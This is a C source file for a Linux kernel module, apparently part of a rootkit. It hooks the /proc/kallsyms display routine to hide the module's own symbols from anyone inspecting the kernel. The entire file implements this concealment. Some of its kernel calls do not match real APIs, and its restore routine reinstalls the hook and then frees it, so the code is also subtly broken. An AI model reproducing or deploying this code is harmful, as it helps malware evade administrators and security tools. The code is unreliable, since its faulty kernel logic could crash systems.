#include "hide_module.h"
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/kallsyms.h>
#include <linux/slab.h>

static int (*original_kallsyms_show)(struct seq_file *, void *);
static struct proc_ops *kallsyms_proc_ops = NULL;
static bool kallsyms_hidden = false;

static int hooked_kallsyms_show(struct seq_file *m, void *v)
{
    struct module *mod = this_module_ptr;
    const char *name;
    unsigned long addr;
    char type;
    char mod_name[MODULE_NAME_LEN];
    
    if (!kallsyms_hidden || !mod)
        return original_kallsyms_show(m, v);
    
    if (kallsyms_get_symbol_info(v, &addr, &type, &name, mod_name)) {
        if (strcmp(mod_name, mod->name) == 0) {
            return 0;
        }
    }
    
    return original_kallsyms_show(m, v);
}

int hide_module_kallsyms(void)
{
    struct proc_dir_entry *entry;
    
    if (kallsyms_hidden)
        return 0;
    
    entry = proc_lookup("kallsyms", proc_root);
    if (!entry) {
        pr_warn("kernel_hide: /proc/kallsyms not found\n");
        return -ENOENT;
    }
    
    if (entry->proc_fops && entry->proc_fops->seq_show) {
        original_kallsyms_show = entry->proc_fops->seq_show;
        
        kallsyms_proc_ops = kmalloc(sizeof(struct proc_ops), GFP_KERNEL);
        if (!kallsyms_proc_ops) {
            proc_put(entry);
            return -ENOMEM;
        }
        
        memcpy(kallsyms_proc_ops, entry->proc_fops, sizeof(struct proc_ops));
        kallsyms_proc_ops->proc_seq_show = hooked_kallsyms_show;
        
        proc_set_user(entry, kallsyms_proc_ops);
    }
    
    proc_put(entry);
    kallsyms_hidden = true;
    pr_info("kernel_hide: Module symbols filtered from /proc/kallsyms\n");
    
    return 0;
}

void restore_module_kallsyms(void)
{
    struct proc_dir_entry *entry;
    
    if (!kallsyms_hidden)
        return;
    
    entry = proc_lookup("kallsyms", proc_root);
    if (entry && kallsyms_proc_ops) {
        proc_set_user(entry, kallsyms_proc_ops);
        kfree(kallsyms_proc_ops);
        kallsyms_proc_ops = NULL;
    }
    
    if (entry)
        proc_put(entry);
    
    kallsyms_hidden = false;
    pr_info("kernel_hide: Module symbols restored in /proc/kallsyms\n");
}